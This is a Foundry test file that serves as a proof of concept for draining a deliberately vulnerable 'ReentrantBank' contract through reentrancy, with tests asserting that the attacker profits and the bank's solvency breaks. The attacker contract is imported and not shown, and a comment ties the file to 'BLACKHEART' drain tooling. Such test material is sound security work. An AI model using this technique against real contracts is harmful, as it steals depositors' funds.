// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {ReentrantBank} from "../src/ReentrantBank.sol";
import {Attacker} from "../src/Attacker.sol";

/// @notice Adversarial PoC: drain the bank via reentrancy.
/// @dev Proves BLACKHEART's smart-contract tooling produces a working drain.
contract ReentrantBankTest is Test {
    ReentrantBank bank;
    Attacker attacker;

    function setUp() public {
        bank = new ReentrantBank();
        attacker = new Attacker(address(bank));
        // Honest depositor provides the funds the attacker steals.
        vm.deal(address(this), 6 ether);
        bank.deposit{value: 5 ether}();
    }

    function test_drain_via_reentrancy() public {
        assertEq(bank.totalBalance(), 5 ether, "bank funded");

        vm.deal(address(attacker), 1 ether);
        attacker.attack{value: 1 ether}();

        // The attacker recovers more than it deposited.
        assertGt(attacker.loot(), 1 ether, "attacker profited");
        // The bank is drained of the honest depositor's funds.
        assertLt(bank.totalBalance(), 5 ether, "bank lost funds");
    }

    /// @notice Invariant: the bank always holds at least the sum of balances.
    function test_invariant_solvency_broken_by_attacker() public {
        vm.deal(address(attacker), 1 ether);
        attacker.attack{value: 1 ether}();
        // Solvency invariant: contract balance must cover tracked deposits.
        assertGe(bank.totalBalance(), bank.totalDeposits(), "solvency invariant");
    }
}
